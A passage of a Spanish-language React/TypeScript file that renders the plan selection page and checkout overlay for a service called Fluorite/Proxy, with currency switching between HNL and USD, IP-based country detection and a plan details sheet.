          <a href={LEGAL_URL} target="_blank" rel="noopener noreferrer" className="underline decoration-[#9b9b9b] underline-offset-[3px]">Políticas de seguridad</a>.
          Además, autorizas el cobro por el servicio descrito en {currency} a la tasa de cambio que se muestra o que esté vigente al momento de la facturación.
        </p>

        <p className="mt-[12px] text-center text-[13px] leading-[1.5] text-[#5c5c5c]">
          Fluorite/Proxy proporciona este servicio conforme a sus{" "}
          <a href={LEGAL_URL} target="_blank" rel="noopener noreferrer" className="underline decoration-[#9b9b9b] underline-offset-[3px]">Condiciones</a> y sus{" "}
          <a href={LEGAL_URL} target="_blank" rel="noopener noreferrer" className="underline decoration-[#9b9b9b] underline-offset-[3px]">Políticas de seguridad</a>.
        </p>

        <div className="mt-[15px] flex justify-center">
          <span className="flex items-center gap-[7px] rounded-full border border-[#e0e0e0] bg-white px-[12px] py-[7px] text-[13px] text-[#111]">
            Vendido a través de <LinkGlyph small />
          </span>
        </div>
      </div>
    </form>
  );
}

/* ================= PÁGINA ================= */

function PlansPage() {
  const [selected, setSelected] = useState<ServicePlan | null>(null);
  const [step, setStep] = useState<Step>("plans");

  const [country, setCountry] = useState<Country>(() => guessCountry());
  const [save, setSave] = useState(false);
  const [annual, setAnnual] = useState(false);
  const [currency, setCurrency] = useState<"HNL" | "USD">(() => (guessCountry().code === "HN" ? "HNL" : "USD"));
  const [legal, setLegal] = useState<Legal>(null);

  const [booting, setBooting] = useState(false);
  const [fading, setFading] = useState(false);
  const [minElapsed, setMinElapsed] = useState(false);
  const [ready, setReady] = useState(false);

  const basePlan: ServicePlan = selected ?? plans[0];
  const plan: ServicePlan = annual ? plans[2] : basePlan;

  const fmt = (usd: number) => `${currency} ${(currency === "HNL" ? usd * HNL_RATE : usd).toFixed(2)}`;
  const amountDue = fmt(plan.amountCents / 100);
  const perDay = fmt(plan.amountCents / 100 / plan.durationDays);
  const period = `${plan.durationDays} días`;

  useEffect(() => {
    let alive = true;
    fetch("https://ipwho.is/")
      .then((r) => r.json())
      .then((d: { country_code?: string }) => {
        if (!alive || !d?.country_code) return;
        const c = findCountry(d.country_code);
        if (c) {
          setCountry(c);
          setCurrency(c.code === "HN" ? "HNL" : "USD");
        }
      })
      .catch(() => {});
    return () => { alive = false; };
  }, []);

  useEffect(() => {
    if (step !== "pay") return;
    const prev = document.body.style.overflow;
    const prevOver = document.body.style.overscrollBehavior;
    document.body.style.overflow = "hidden";
    document.body.style.overscrollBehavior = "none";
    return () => {
      document.body.style.overflow = prev;
      document.body.style.overscrollBehavior = prevOver;
    };
  }, [step]);

  useEffect(() => {
    if (!booting) return;
    const prev = document.body.style.overflow;
    document.body.style.overflow = "hidden";
    return () => { document.body.style.overflow = prev; };
  }, [booting]);

  useEffect(() => {
    if (step !== "pay") { setReady(false); return; }
    const id = window.requestAnimationFrame(() => setReady(true));
    return () => window.cancelAnimationFrame(id);
  }, [step]);

  useEffect(() => {
    if (!booting) return;
    const id = window.setTimeout(() => setMinElapsed(true), 3000);
    return () => window.clearTimeout(id);
  }, [booting]);

  useEffect(() => {
    if (!booting || !minElapsed || !ready) return;
    setFading(true);
    const id = window.setTimeout(() => {
      setBooting(false);
      setFading(false);
      setMinElapsed(false);
    }, 420);
    return () => window.clearTimeout(id);
  }, [booting, minElapsed, ready]);

  useEffect(() => {
    const onPop = () => {
      setStep("plans");
      setLegal(null);
      setBooting(false);
      setFading(false);
    };
    window.addEventListener("popstate", onPop);
    return () => window.removeEventListener("popstate", onPop);
  }, []);

  const openCheckout = (p: ServicePlan) => {
    setSelected(p);
    setAnnual(false);
    setLegal(null);
    setReady(false);
    setMinElapsed(false);
    setFading(false);
    setBooting(true);
    setStep("pay");
    try { window.history.pushState({ vh: "pay" }, ""); } catch { /* noop */ }
  };

  const goBack = () => {
    setLegal(null);
    setBooting(false);
    setFading(false);
    setMinElapsed(false);
    if ((window.history.state as { vh?: string } | null)?.vh === "pay") window.history.back();
    else setStep("plans");
  };

  useEffect(() => {
    if (step !== "pay") return;
    const onKey = (e: KeyboardEvent) => {
      if (e.key !== "Escape") return;
      if (legal) setLegal(null);
      else goBack();
    };
    window.addEventListener("keydown", onKey);
    return () => window.removeEventListener("keydown", onKey);
  });

  return (
    <main className="plans-scene">
      <div className="plans-ambient" aria-hidden="true" />
      <div className="plans-shell">
        <nav className="plans-nav" aria-label="Navegación de planes">
          <Link to="/login" className="plans-back"><ArrowLeft size={16} /> Volver al acceso</Link>
          <span className="plans-nav-note">Fluorite/Proxy</span>
        </nav>

        <header className="plans-header">
          <h1>Fluorite<span>/Proxy</span></h1>
        </header>

        <section className="plans-list" aria-label="Planes disponibles">
          {plans.map((plan, index) => {
            const isSelected = selected?.id === plan.id;
            return (
              <article
                key={plan.id}
                className={`plan-card plan-card-${index + 1}`}
                data-selected={isSelected}
                aria-labelledby={`${plan.id}-title`}
              >
                <div className="plan-identity">
                  <span className="plan-eyebrow">{plan.eyebrow}</span>
                  <div className="plan-price"><strong>${plan.amountCents / 100}</strong><span>USD</span></div>
                  <h2 id={`${plan.id}-title`}>{plan.name} · {plan.durationDays} días</h2>
                </div>
                <div className="plan-copy">
                  <p>{plan.description}</p>
                  <ul className="plan-features">
                    {[`${plan.durationDays} días de servicio`, "Instalación gratuita", "Compatible con iOS y Android", "Servicio siempre actualizado", plan.detail].map((feature) => (
                      <li key={feature}>
                        <span className="plan-feature-icon" aria-hidden="true" />
                        <span className="plan-feature-text">{feature}</span>
                      </li>
                    ))}
                  </ul>
                </div>
                <div className="plan-action">
                  <button type="button" aria-pressed={isSelected} onClick={() => openCheckout(plan)}>
                    {isSelected ? "Seleccionado" : "Seleccionar"}
                  </button>
                </div>
              </article>
            );
          })}
        </section>
        <p className="plans-swipe">Desliza para explorar los tres planes <span aria-hidden="true">↔</span></p>

        <footer className="plans-footer"><span>iOS & Android</span><span className="plans-footer-dot" /><span>Instalación gratuita</span><span className="plans-footer-dot" /><span>Fluorite/Proxy</span></footer>
      </div>

      {/* ================= CHECKOUT ================= */}
      {step === "pay" && selected && (
        <div
          className="fixed inset-0 z-[80] overflow-y-auto overscroll-contain bg-white"
          style={{ WebkitOverflowScrolling: "touch" }}
        >
          {/* banda negra fija: el rebote de arriba se ve negro */}
          <div aria-hidden="true" className="pointer-events-none fixed inset-x-0 top-0 h-[260px] bg-black" />

          <div className="relative min-h-full bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
            <style>{`
              @keyframes ps-sheet { from { transform: translateY(100%) } to { transform: translateY(0) } }
              @keyframes ps-veil { from { opacity: 0 } to { opacity: 1 } }
              .ps-sheet { animation: ps-sheet .34s cubic-bezier(.32,.72,0,1) both; }
              .ps-veil { animation: ps-veil .22s ease-out both; }

              /* el autocompletado ya no pinta los campos de amarillo */
              .vf-form input:-webkit-autofill,
              .vf-form input:-webkit-autofill:hover,
              .vf-form input:-webkit-autofill:focus,
              .vf-form input:-webkit-autofill:active,
              .vf-form select:-webkit-autofill {
                -webkit-box-shadow: 0 0 0 100px #ffffff inset !important;
                box-shadow: 0 0 0 100px #ffffff inset !important;
                -webkit-text-fill-color: #111111 !important;
                caret-color: #111111;
                transition: background-color 99999s ease-out 0s;
              }
              .vf-form input { color: #111111; }
            `}</style>

            <Checkout
              plan={plan}
              amountDue={amountDue}
              perDay={perDay}
              currency={currency}
              setCurrency={setCurrency}
              annual={annual}
              setAnnual={setAnnual}
              save={save}
              setSave={setSave}
              country={country}
              setCountry={setCountry}
              onBack={goBack}
              onDetails={() => setLegal("details")}
            />
          </div>

          {legal && (
            <div className="fixed inset-0 z-[90] flex items-end justify-center">
              <div className="ps-veil absolute inset-0 bg-black/55" onClick={() => setLegal(null)} />
              <div className="ps-sheet relative flex max-h-[86dvh] w-full max-w-[430px] flex-col overflow-hidden rounded-t-[18px] bg-white pb-[env(safe-area-inset-bottom)]">
                <div className="flex items-center justify-between border-b border-[#ececec] px-4 py-3">
                  <h2 className="text-[16px] font-semibold text-[#1a1a1a]">Detalles</h2>
                  <button type="button" onClick={() => setLegal(null)} aria-label="Cerrar"
                    className="flex h-[30px] w-[30px] items-center justify-center rounded-full bg-[#f2f2f2] text-[#6b6b6b] active:bg-[#e6e6e6]">
                    <X className="h-4 w-4" strokeWidth={2.6} />
                  </button>
                </div>

                <div className="overflow-y-auto px-4 py-4">
                  <div className="space-y-4">
                    <div className="rounded-[12px] bg-[#f7f7f7] p-4">
                      <div className="flex items-center justify-between text-[14.5px] text-[#1a1a1a]">
                        <span>Acceso Proxy · {plan.name}</span>
                        <span className="tabular-nums">{amountDue}</span>
                      </div>
                      <div className="mt-2 flex items-center justify-between text-[13px] text-[#6b6b6b]">
                        <span>Pago único</span>
                        <span className="tabular-nums">{period}</span>
                      </div>
                    </div>

                    <div>
                      <p className="mb-2 text-[12.5px] font-medium uppercase tracking-[0.03em] text-[#8a8a8a]">Moneda</p>
                      <div className="grid grid-cols-2 gap-2">
                        {(["HNL", "USD"] as const).map((cur) => {
                          const on = currency === cur;
                          return (
                            <button key={cur} type="button" onClick={() => setCurrency(cur)}
                              className={`flex h-[44px] items-center justify-center gap-2 rounded-[10px] text-[15px] ${on ? "border-[1.5px] border-[#14d96b] bg-[#14d96b]/10 text-[#1a1a1a]" : "bg-[#f4f4f4] text-[#1a1a1a]"}`}>
                              <span className="overflow-hidden rounded-[2px] ring-[0.5px] ring-black/20">
                                <Flag code={cur === "USD" ? "US" : "HN"} />
                              </span>
                              {cur}
                            </button>
                          );
                        })}
                      </div>
                    </div>

                    <div className="flex items-center gap-3 rounded-[12px] bg-[#f7f7f7] px-4 py-3">
                      <div className="min-w-0 flex-1">
                        <p className="text-[14.5px] text-[#1a1a1a]">Ahorra 16% con el plan de 30 días</p>
                        <p className="mt-0.5 text-[12.5px] text-[#6b6b6b]">
                          {perDay}/día · {fmt(plans[2].amountCents / 100)} por 30 días
                        </p>
                      </div>
                      <button type="button" role="switch" aria-checked={annual} onClick={() => setAnnual((v) => !v)}
                        className={`relative h-[26px] w-[44px] shrink-0 rounded-full transition-colors duration-200 ${annual ? "bg-[#30d158]" : "bg-[#d0d0d0]"}`}>
                        <span className="absolute top-[2px] h-[22px] w-[22px] rounded-full bg-white transition-[left] duration-200"
                          style={{ left: annual ? "20px" : "2px" }} />
                      </button>
                    </div>

                    <p className="text-[13px] leading-relaxed text-[#6b6b6b]">
                      1 USD = 27.9562 HNL. Los cargos pueden variar según los tipos de cambio del emisor.
                    </p>
                    <p className="text-[13px] leading-relaxed text-[#6b6b6b]">
                      Se hará un cargo de {amountDue} al confirmar. No hay renovación automática.
                    </p>
                  </div>
                </div>

                <div className="border-t border-[#ececec] px-4 py-3">
                  <button type="button" onClick={() => setLegal(null)}
                    className="h-[44px] w-full rounded-[12px] bg-[#f2f2f2] text-[15px] font-semibold text-[#00b95a] active:bg-[#e6e6e6]">
                    Listo
                  </button>
                </div>
              </div>
            </div>
          )}
        </div>
      )}

      {booting && <CheckoutSkeleton fading={fading} />}
    </main>
  );
}